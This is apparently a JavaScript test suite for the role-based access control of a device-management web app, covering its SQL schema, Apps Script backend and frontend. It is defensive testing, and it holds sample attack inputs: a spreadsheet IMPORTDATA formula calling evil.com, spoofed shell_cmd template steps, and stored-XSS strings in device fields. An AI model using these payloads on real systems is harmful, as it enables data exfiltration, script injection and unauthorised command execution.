import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import vm from "node:vm";

const ROOT = path.resolve(path.dirname(new URL(import.meta.url).pathname.replace(/^\/([A-Z]:)/i, "$1")), "..");
const SQL_PATH = path.join(ROOT, "backend", "supabase_schema.sql");
const CODE_GS_PATH = path.join(ROOT, "backend", "Code.gs");
const APP_JS_PATH = path.join(ROOT, "web", "app.js");

function testSupabaseSchemaRbac() {
  const sql = fs.readFileSync(SQL_PATH, "utf8");

  // 1. Tables & column
  assert.match(sql, /CREATE TABLE IF NOT EXISTS public\.app_users/i);
  assert.match(sql, /CREATE TABLE IF NOT EXISTS public\.app_sessions/i);
  assert.match(sql, /CREATE TABLE IF NOT EXISTS public\.audit_logs/i);
  assert.match(sql, /ALTER TABLE public\.qa_logs ADD COLUMN IF NOT EXISTS performed_by/i);
  assert.match(sql, /CHECK \(role IN \('super_admin', 'technician', 'viewer'\)\)/i);
  assert.ok(!sql.includes("'operator'"), "Không được chứa vai trò operator đã loại bỏ");

  // 2. pgcrypto schema-qualified calls
  assert.match(sql, /extensions\.crypt\(/);
  assert.match(sql, /extensions\.gen_salt\('bf', 10\)/);
  assert.match(sql, /extensions\.gen_random_bytes\(32\)/);

  // 3. Role permissions (technician co devices.check_iot, devices.print_host, devices.import & ota.deploy)
  assert.match(sql, /CREATE OR REPLACE FUNCTION public\.sgl_all_permissions\(\)[\s\S]*?'devices\.check_iot'/);
  assert.match(sql, /CREATE OR REPLACE FUNCTION public\.sgl_all_permissions\(\)[\s\S]*?'devices\.print_host'/);
  const techBlock = sql.match(/WHEN 'technician' THEN ARRAY\[([\s\S]*?)\]/);
  assert.ok(techBlock, "Phải có định nghĩa quyền cho technician");
  for (const perm of [
    "devices.view",
    "devices.check_iot",
    "devices.anydesk",
    "devices.print",
    "devices.print_host",
    "devices.edit",
    "devices.import",
    "qa.view",
    "ota.deploy"
  ]) {
    assert.ok(techBlock[1].includes(`'${perm}'`), `technician phải có quyền ${perm}`);
  }
  const viewerBlock = sql.match(/WHEN 'viewer' THEN ARRAY\[([\s\S]*?)\]/);
  assert.ok(viewerBlock, "Phải có định nghĩa quyền cho viewer");
  assert.ok(!viewerBlock[1].includes("'devices.check_iot'"), "viewer mặc định không có quyền devices.check_iot");
  assert.ok(!viewerBlock[1].includes("'devices.print_host'"), "viewer mặc định không có quyền devices.print_host");
  assert.ok(!techBlock[1].includes("'qa.manage'"));
  assert.ok(!techBlock[1].includes("'templates.manage'"));
  assert.ok(!techBlock[1].includes("'settings.manage'"));
  assert.ok(!techBlock[1].includes("'users.manage'"));

  const printerCfgGuard = sql.match(/IF v_is_printer_cfg THEN([\s\S]*?)ELSE/);
  assert.ok(printerCfgGuard, "Phải có nhánh kiểm tra riêng cho sgl_printer_config");
  assert.ok(printerCfgGuard[1].includes("'devices.print_host'"), "sgl_printer_config phải yêu cầu quyền devices.print_host");
  assert.ok(!printerCfgGuard[1].includes("'devices.print'"), "sgl_printer_config không dùng chung quyền devices.print");

  // 4. Anti-lockout & FORBIDDEN vs UNAUTHORIZED
  assert.match(sql, /'code', 'FORBIDDEN'/);
  assert.match(sql, /'code', 'UNAUTHORIZED'/);
  assert.match(sql, /Quản trị tối cao \(super_admin\) đang hoạt động cuối cùng/);
  assert.match(sql, /Không thể tự khóa tài khoản đang đăng nhập/);

  // 5. Wave 1 security & integrity invariants
  assert.match(sql, /REVOKE ALL ON FUNCTION public\.sgl_upsert_device\(TEXT, TEXT, JSONB\) FROM PUBLIC, anon, authenticated;/);
  assert.match(sql, /REVOKE ALL ON FUNCTION public\.sgl_record_qa_event\(TEXT, TEXT, TEXT, TEXT, TEXT, TEXT, TEXT, TEXT\) FROM PUBLIC, anon, authenticated;/);
  assert.match(sql, /FOR UPDATE SKIP LOCKED/);
  assert.match(sql, /IF v_action = 'delete_qa_log'[\s\S]*sgl_project_allowed\(v_allowed_projs, v_proj\)/);
  assert.match(sql, /DELETE FROM public\.qa_logs[\s\S]*AND mac <> v_target_dev\.mac/);

  console.log("✅ Supabase SQL RBAC schema & rules passed");
}

function loadCodeGsSandbox(mockSupabaseVerifyHandler) {
  const code = fs.readFileSync(CODE_GS_PATH, "utf8");
  const cacheStore = {};
  const sandbox = {
    console,
    Logger: { log: () => {} },
    UrlFetchApp: {
      fetch: (_url, opts) => {
        const body = JSON.parse(opts.payload || "{}").payload || {};
        const res = mockSupabaseVerifyHandler(body);
        return {
          getResponseCode: () => 200,
          getContentText: () => JSON.stringify(res)
        };
      }
    },
    CacheService: {
      getScriptCache: () => ({
        get: (k) => (Object.prototype.hasOwnProperty.call(cacheStore, k) ? cacheStore[k] : null),
        put: (k, v) => { cacheStore[k] = String(v); }
      })
    },
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: () => "",
        setProperty: () => {}
      })
    },
    Utilities: {
      DigestAlgorithm: { SHA_256: "SHA_256" },
      Charset: { UTF_8: "UTF_8" },
      computeDigest: (_alg, str) => Array.from(crypto.createHash("sha256").update(String(str), "utf8").digest())
    }
  };
  vm.createContext(sandbox);
  vm.runInContext(code, sandbox, { filename: "Code.gs" });
  return sandbox;
}

function testCodeGsRbacBridge() {
  const techUser = {
    id: 2,
    username: "kythuat01",
    role: "technician",
    permissions: ["devices.view", "devices.check_iot", "devices.anydesk", "devices.print", "devices.print_host", "devices.edit", "devices.import", "qa.view", "ota.deploy"]
  };
  const techNoHostUser = {
    id: 5,
    username: "kythuat_nohost",
    role: "technician",
    permissions: ["devices.view", "devices.check_iot", "devices.anydesk", "devices.print", "devices.edit", "devices.import", "qa.view", "ota.deploy"]
  };
  const viewerUser = {
    id: 3,
    username: "ketoan01",
    role: "viewer",
    permissions: ["devices.view", "qa.view"]
  };
  const viewerWithCheckIot = {
    id: 4,
    username: "ketoan_iot",
    role: "viewer",
    permissions: ["devices.view", "devices.check_iot", "qa.view"]
  };

  const sandbox = loadCodeGsSandbox((payload) => {
    if (payload.action === "verify_auth") {
      if (payload.auth_token === "sgl_sess_tech_valid") {
        return { status: "ok", authenticated: true, user: techUser };
      }
      if (payload.auth_token === "sgl_sess_tech_nohost_valid") {
        return { status: "ok", authenticated: true, user: techNoHostUser };
      }
      if (payload.auth_token === "sgl_sess_viewer_valid") {
        return { status: "ok", authenticated: true, user: viewerUser };
      }
      if (payload.auth_token === "sgl_sess_viewer_iot_valid") {
        return { status: "ok", authenticated: true, user: viewerWithCheckIot };
      }
    }
    return { status: "error", code: "UNAUTHORIZED", message: "Invalid token" };
  });

  // Technician allowed actions
  assert.equal(sandbox.requireActionAuth("get_iot_statuses", { auth_token: "sgl_sess_tech_valid" }), null);
  assert.equal(sandbox.requireActionAuth("sync_device_to_external_sheet", { auth_token: "sgl_sess_tech_valid" }), null);
  assert.equal(sandbox.requireActionAuth("create_task", { auth_token: "sgl_sess_tech_valid" }), null);
  assert.equal(
    sandbox.requireActionAuth("save_template", {
      auth_token: "sgl_sess_tech_valid",
      template_name: "sgl_printer_config",
      steps_json: JSON.stringify([{ action: "printer_server", params: { url: "https://demo.trycloudflare.com" } }])
    }),
    null
  );

  // Technician with devices.print_host still cannot save non-printer templates or spoof steps
  const techSpoofPrinter = sandbox.requireActionAuth("save_template", {
    auth_token: "sgl_sess_tech_valid",
    template_name: "sgl_printer_config",
    steps_json: JSON.stringify([{ action: "shell_cmd", params: { cmd: "id" } }])
  });
  assert.equal(techSpoofPrinter.code, "FORBIDDEN");
  const techOtherTpl = sandbox.requireActionAuth("save_template", {
    auth_token: "sgl_sess_tech_valid",
    template_name: "other_tpl",
    steps_json: JSON.stringify([{ action: "printer_server", params: { url: "https://demo.trycloudflare.com" } }])
  });
  assert.equal(techOtherTpl.code, "FORBIDDEN");

  // Technician without devices.print_host (even with devices.print) cannot save sgl_printer_config
  const techNoHostRes = sandbox.requireActionAuth("save_template", {
    auth_token: "sgl_sess_tech_nohost_valid",
    template_name: "sgl_printer_config",
    steps_json: JSON.stringify([{ action: "printer_server", params: { url: "https://demo.trycloudflare.com" } }])
  });
  assert.equal(techNoHostRes.code, "FORBIDDEN");

  // Technician forbidden actions
  const techSaveExt = sandbox.requireActionAuth("save_external_sheet_config", { auth_token: "sgl_sess_tech_valid" });
  assert.equal(techSaveExt.code, "FORBIDDEN");
  const techDelQa = sandbox.requireActionAuth("delete_qa_log", { auth_token: "sgl_sess_tech_valid" });
  assert.equal(techDelQa.code, "FORBIDDEN");

  // Viewer allowed vs forbidden (devices.check_iot split out from devices.view)
  assert.equal(sandbox.requireActionAuth("get_qa_logs", { auth_token: "sgl_sess_viewer_valid" }), null);
  const viewerIot = sandbox.requireActionAuth("get_iot_statuses", { auth_token: "sgl_sess_viewer_valid" });
  assert.equal(viewerIot.code, "FORBIDDEN");
  assert.equal(sandbox.requireActionAuth("get_iot_statuses", { auth_token: "sgl_sess_viewer_iot_valid" }), null);
  const viewerExt = sandbox.requireActionAuth("sync_device_to_external_sheet", { auth_token: "sgl_sess_viewer_valid" });
  assert.equal(viewerExt.code, "FORBIDDEN");

  // User with devices.edit (without devices.import) can trigger auto external sync, but NOT manual push
  const editOnlyUser = {
    id: 5,
    username: "editonly",
    role: "viewer",
    permissions: ["devices.view", "devices.edit"]
  };
  const prevCallRpc = sandbox.callSupabaseRpcFromGas;
  sandbox.callSupabaseRpcFromGas = (payload) => {
    if (payload.auth_token === "sgl_sess_editonly_valid") {
      return { status: "ok", authenticated: true, user: editOnlyUser };
    }
    return prevCallRpc(payload);
  };
  assert.equal(
    sandbox.requireActionAuth("sync_device_to_external_sheet", { auth_token: "sgl_sess_editonly_valid", auto: true }),
    null
  );
  const editOnlyManualExt = sandbox.requireActionAuth("sync_device_to_external_sheet", {
    auth_token: "sgl_sess_editonly_valid"
  });
  assert.equal(editOnlyManualExt.code, "FORBIDDEN");
  sandbox.callSupabaseRpcFromGas = prevCallRpc;

  // Invalid session token -> UNAUTHORIZED
  const badTok = sandbox.requireActionAuth("get_iot_statuses", { auth_token: "sgl_sess_invalid" });
  assert.equal(badTok.code, "UNAUTHORIZED");

  // Wave 2 Code.gs invariants: Formula sanitization & handleCreateTask template creation privilege check
  assert.equal(sandbox.sanitizeSheetCell("=IMPORTDATA(\"https://evil.com\")"), "'=IMPORTDATA(\"https://evil.com\")");
  assert.equal(sandbox.sanitizeSheetCell("Normal text"), "Normal text");

  sandbox.LockService = { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) };
  sandbox.getSheet = () => ({});
  sandbox.getSheetRowsAsObjects = () => [];
  const techCreateTplRes = sandbox.handleCreateTask({
    auth_token: "sgl_sess_tech_valid",
    template_name: "rogue_tpl",
    target_macs: ["AABBCCDDEEFF"],
    steps_json: JSON.stringify([{ action: "shell_cmd", params: { cmd: "id" } }])
  });
  assert.equal(techCreateTplRes.code, "FORBIDDEN");

  console.log("✅ Code.gs RBAC verification bridge tests passed");
}

function loadFrontendSandbox() {
  const code = fs.readFileSync(APP_JS_PATH, "utf8");
  const localMap = {};
  const sessionMap = {};
  const elements = {};
  const makeEl = (id) => {
    if (!elements[id]) {
      elements[id] = {
        id,
        value: "",
        textContent: "",
        innerHTML: "",
        checked: false,
        hidden: false,
        disabled: false,
        style: {},
        classList: { add: () => {}, remove: () => {}, toggle: () => {}, contains: () => false },
        setAttribute: () => {},
        removeAttribute: () => {},
        querySelector: () => null,
        querySelectorAll: () => []
      };
    }
    return elements[id];
  };

  let logoutCalls = 0;
  const toasts = [];
  const storageApi = (map) => ({
    getItem: (k) => (Object.prototype.hasOwnProperty.call(map, k) ? map[k] : null),
    setItem: (k, v) => { map[k] = String(v); },
    removeItem: (k) => { delete map[k]; }
  });

  const sandbox = {
    console,
    setTimeout,
    clearTimeout,
    setInterval: () => 1,
    clearInterval: () => {},
    URL,
    Blob,
    fetch: async () => ({
      ok: true,
      status: 200,
      text: async () => JSON.stringify({ status: "error", code: "FORBIDDEN", message: "Không có quyền" })
    }),
    AbortController,
    window: {
      location: { search: "", hostname: "example.github.io", origin: "https://example.github.io", href: "" },
      matchMedia: () => ({ matches: false, addEventListener: () => {} }),
      addEventListener: () => {}
    },
    document: {
      hidden: false,
      querySelector: () => ({ content: "" }),
      querySelectorAll: () => [],
      getElementById: (id) => makeEl(id),
      addEventListener: () => {},
      documentElement: { style: {} },
      body: { classList: { toggle: () => {} } }
    },
    localStorage: storageApi(localMap),
    sessionStorage: storageApi(sessionMap),
    navigator: { userAgent: "node-test" }
  };

  vm.createContext(sandbox);
  vm.runInContext(code, sandbox, { filename: "app.js" });

  // Wrap showToast and handleLogout to observe behavior
  const origLogout = sandbox.handleLogout;
  sandbox.showToast = (msg, isError) => toasts.push({ msg, isError: !!isError });
  sandbox.handleLogout = (msg) => {
    logoutCalls++;
    return origLogout(msg);
  };
  sandbox.RBAC_ROLES = vm.runInContext("RBAC_ROLES", sandbox);
  sandbox.state = vm.runInContext("state", sandbox);
  makeEl("selFilterProject").value = "ALL";
  makeEl("selFilterSoftware").value = "ALL";
  makeEl("selFilterStatus").value = "ALL";

  return { sandbox, elements, toasts, getLogoutCalls: () => logoutCalls, resetCounters: () => { logoutCalls = 0; toasts.length = 0; } };
}

async function testFrontendRbac() {
  const { sandbox, elements, toasts, getLogoutCalls, resetCounters } = loadFrontendSandbox();

  // 1. Roles check (3 roles, no operator)
  const roleKeys = Object.keys(sandbox.RBAC_ROLES);
  assert.deepEqual(roleKeys.sort(), ["super_admin", "technician", "viewer"]);

  const techPerms = sandbox.computeEffectivePermissions("technician", [], []);
  assert.ok(techPerms.includes("devices.check_iot"));
  assert.ok(techPerms.includes("devices.print_host"));
  assert.ok(techPerms.includes("devices.import"));
  assert.ok(techPerms.includes("ota.deploy"));
  assert.ok(!techPerms.includes("templates.manage"));
  assert.ok(!techPerms.includes("settings.manage"));
  assert.ok(!techPerms.includes("users.manage"));

  const viewerPerms = sandbox.computeEffectivePermissions("viewer", [], []);
  assert.ok(viewerPerms.includes("devices.view"));
  assert.ok(!viewerPerms.includes("devices.check_iot"));
  assert.ok(!viewerPerms.includes("devices.print_host"));

  // Override grant & revoke
  const customTech = sandbox.computeEffectivePermissions("technician", ["templates.manage"], ["devices.anydesk"]);
  assert.ok(customTech.includes("templates.manage"));
  assert.ok(!customTech.includes("devices.anydesk"));

  // 2. Validate session object (supabase_rbac)
  const normSess = sandbox.validateAndNormalizeSessionObj({
    mode: "supabase_rbac",
    token: "sgl_sess_abcdef123456",
    user: { id: 2, username: "kythuat01", full_name: "Ky Thuat", role: "technician" },
    expiresAt: Date.now() + 60000
  });
  assert.ok(normSess);
  assert.equal(normSess.user.role, "technician");
  assert.ok(normSess.user.permissions.includes("ota.deploy"));

  // 3. Tab access & renderDeviceTable for viewer
  sandbox.state.currentUser = {
    id: 3,
    username: "ketoan",
    full_name: "Ke Toan",
    role: "viewer",
    permissions: ["devices.view", "qa.view"]
  };
  assert.equal(sandbox.canAccessTab("tab-dashboard"), true);
  assert.equal(sandbox.canAccessTab("tab-deploy"), false);
  assert.equal(sandbox.canAccessTab("tab-builder"), false);
  assert.equal(sandbox.canAccessTab("tab-settings"), false);
  assert.equal(sandbox.canAccessTab("tab-users"), false);

  sandbox.state.devices = [{
    mac: "AABBCCDDEEFF",
    anydesk_id: "123456789",
    iot_id: "11250",
    project: "Xa A",
    software: "Radio 3.6",
    status: "online",
    last_seen: new Date().toISOString()
  }];
  sandbox.renderDeviceTable();
  const viewerHtml = elements["deviceTableBody"].innerHTML;
  assert.ok(viewerHtml.includes("Chỉ xem"), "Viewer phải thấy nhãn Chỉ xem ở cột thao tác");
  assert.ok(!viewerHtml.includes('data-action="check-iot"'), "Viewer mặc định không được thấy nút Check IoT");
  assert.ok(!viewerHtml.includes('data-action="connect-anydesk"'), "Viewer không được thấy nút AnyDesk");
  assert.ok(!viewerHtml.includes('data-action="quick-assign"'), "Viewer không được thấy nút Dự án");
  assert.ok(!viewerHtml.includes('data-action="print-label"'), "Viewer không được thấy nút In Tem");
  assert.ok(!viewerHtml.includes('data-action="edit-iot"'), "Viewer không được thấy nút Sửa IoT");

  // 3b. Viewer calling checkSingleIotStatus directly must be blocked client-side without fetch
  resetCounters();
  let fetchCalledForBlockedIot = false;
  const origFetch = sandbox.fetch;
  sandbox.fetch = async (...args) => {
    fetchCalledForBlockedIot = true;
    return origFetch(...args);
  };
  await sandbox.checkSingleIotStatus("11250");
  assert.equal(fetchCalledForBlockedIot, false);
  assert.ok(toasts.some(t => t.isError && t.msg.includes("chưa được cấp quyền")));
  sandbox.fetch = origFetch;

  // 4. Technician renderDeviceTable has Check IoT, AnyDesk, Dự án, In Tem, Sửa IoT (and no inline onclick XSS)
  sandbox.state.currentUser = {
    id: 2,
    username: "kythuat",
    full_name: "Ky Thuat",
    role: "technician",
    permissions: sandbox.computeEffectivePermissions("technician", [], [])
  };
  assert.equal(sandbox.canAccessTab("tab-deploy"), true);
  assert.equal(sandbox.canAccessTab("tab-builder"), false);
  sandbox.renderDeviceTable();
  const techHtml = elements["deviceTableBody"].innerHTML;
  assert.ok(techHtml.includes('data-action="check-iot"'));
  assert.ok(techHtml.includes('data-action="connect-anydesk"'));
  assert.ok(techHtml.includes('data-action="quick-assign"'));
  assert.ok(techHtml.includes('data-action="print-label"'));
  assert.ok(techHtml.includes('data-action="edit-iot"'));
  assert.ok(!techHtml.includes("onclick="), "Không được sinh inline onclick trong bảng thiết bị");

  // 4a. Revoking devices.check_iot from technician hides data-action="check-iot"
  sandbox.state.currentUser = {
    id: 2,
    username: "kythuat",
    full_name: "Ky Thuat",
    role: "technician",
    permissions: sandbox.computeEffectivePermissions("technician", [], ["devices.check_iot"])
  };
  sandbox.renderDeviceTable();
  const techNoIotHtml = elements["deviceTableBody"].innerHTML;
  assert.ok(!techNoIotHtml.includes('data-action="check-iot"'), "Thu hồi devices.check_iot phải ẩn nút Check IoT");
  assert.ok(techNoIotHtml.includes('data-action="connect-anydesk"'));

  // 4b. When feature kill-switch is explicitly turned off, technician also cannot see/call Check IoT
  sandbox.state.currentUser = {
    id: 2,
    username: "kythuat",
    full_name: "Ky Thuat",
    role: "technician",
    permissions: sandbox.computeEffectivePermissions("technician", [], [])
  };
  sandbox.CMSIOT_CHECK_ENABLED = false;
  sandbox.renderDeviceTable();
  const techPausedHtml = elements["deviceTableBody"].innerHTML;
  assert.ok(!techPausedHtml.includes('data-action="check-iot"'), "Khi CMSIOT_CHECK_ENABLED = false thì technician cũng không thấy nút Check IoT");
  resetCounters();
  let fetchCalledWhilePaused = false;
  const origFetchPaused = sandbox.fetch;
  sandbox.fetch = async (...args) => {
    fetchCalledWhilePaused = true;
    return origFetchPaused(...args);
  };
  await sandbox.checkSingleIotStatus("11250");
  assert.equal(fetchCalledWhilePaused, false);
  assert.ok(toasts.some(t => t.isError && t.msg.includes("tạm tắt")));
  sandbox.fetch = origFetchPaused;
  sandbox.CMSIOT_CHECK_ENABLED = true;

  // 4c. devices.print_host gates autoSyncLocalTunnel() & savePrinterHostUrl()
  resetCounters();
  const origFetchForHost = sandbox.fetch;
  let hostFetchCalls = [];
  sandbox.fetch = async (url, opts) => {
    hostFetchCalls.push({ url, opts });
    return {
      ok: true,
      status: 200,
      text: async () => JSON.stringify({ status: "ok" }),
      json: async () => ({ status: "ok" })
    };
  };
  sandbox.state.currentUser = {
    id: 5,
    username: "kythuat_nohost",
    full_name: "Ky Thuat Khong Host",
    role: "technician",
    permissions: sandbox.computeEffectivePermissions("technician", [], ["devices.print_host"])
  };
  sandbox.localStorage.setItem("sgl_auth_session", JSON.stringify({
    mode: "supabase_rbac",
    token: "sgl_sess_nohost",
    user: sandbox.state.currentUser,
    expiresAt: Date.now() + 60000
  }));
  sandbox.document.getElementById("txtModalPrinterHostUrl").value = "https://abc-demo.trycloudflare.com";
  await sandbox.autoSyncLocalTunnel(0);
  assert.equal(hostFetchCalls.length, 0, "Không có devices.print_host thì không được autoSyncLocalTunnel");
  await sandbox.savePrinterHostUrl({ preventDefault: () => {} });
  assert.equal(hostFetchCalls.length, 0, "Không có devices.print_host thì không được gửi savePrinterHostUrl");
  assert.ok(toasts.some(t => t.isError && t.msg.includes("chưa được cấp quyền")));

  resetCounters();
  hostFetchCalls = [];
  sandbox.state.currentUser = {
    id: 2,
    username: "kythuat",
    full_name: "Ky Thuat",
    role: "technician",
    permissions: sandbox.computeEffectivePermissions("technician", [], [])
  };
  sandbox.localStorage.setItem("sgl_auth_session", JSON.stringify({
    mode: "supabase_rbac",
    token: "sgl_sess_tech_host",
    user: sandbox.state.currentUser,
    expiresAt: Date.now() + 60000
  }));
  await sandbox.savePrinterHostUrl({ preventDefault: () => {} });
  assert.equal(hostFetchCalls.length, 1);
  const savedHostBody = JSON.parse(hostFetchCalls[0].opts.body);
  const hostPayload = savedHostBody.payload || savedHostBody;
  assert.equal(hostPayload.action, "save_template");
  assert.equal(hostPayload.template_name, "sgl_printer_config");
  sandbox.fetch = origFetchForHost;

  // 4b. Stored XSS payload in device fields must be safely escaped in data-* attributes
  sandbox.state.devices = [{
    mac: "112233445566",
    anydesk_id: "987654321",
    iot_id: "123');alert(1)//",
    project: "\" onmouseover=\"alert(1)",
    software: "Radio 3.6",
    status: "online",
    last_seen: new Date().toISOString()
  }];
  sandbox.renderDeviceTable();
  const xssHtml = elements["deviceTableBody"].innerHTML;
  assert.ok(!xssHtml.includes("onclick="));
  assert.ok(!xssHtml.includes('" onmouseover="'));
  assert.ok(xssHtml.includes("&quot; onmouseover=&quot;alert(1)"));

  // 5. FORBIDDEN response must NOT trigger logout; UNAUTHORIZED must trigger logout
  resetCounters();
  const forbRes = await sandbox.apiSupabaseRpc({ action: "save_template" });
  assert.equal(forbRes.code, "FORBIDDEN");
  assert.equal(getLogoutCalls(), 0);
  assert.ok(toasts.some(t => t.isError && t.msg.includes("Không có quyền")));

  resetCounters();
  sandbox.fetch = async () => ({
    ok: true,
    status: 200,
    text: async () => JSON.stringify({ status: "error", code: "UNAUTHORIZED", message: "Expired" })
  });
  await assert.rejects(() => sandbox.apiSupabaseRpc({ action: "get_devices" }), /Expired/);
  assert.equal(getLogoutCalls(), 1);

  console.log("✅ Frontend RBAC permissions, UI hiding & error handling tests passed");
}

testSupabaseSchemaRbac();
testCodeGsRbacBridge();
await testFrontendRbac();
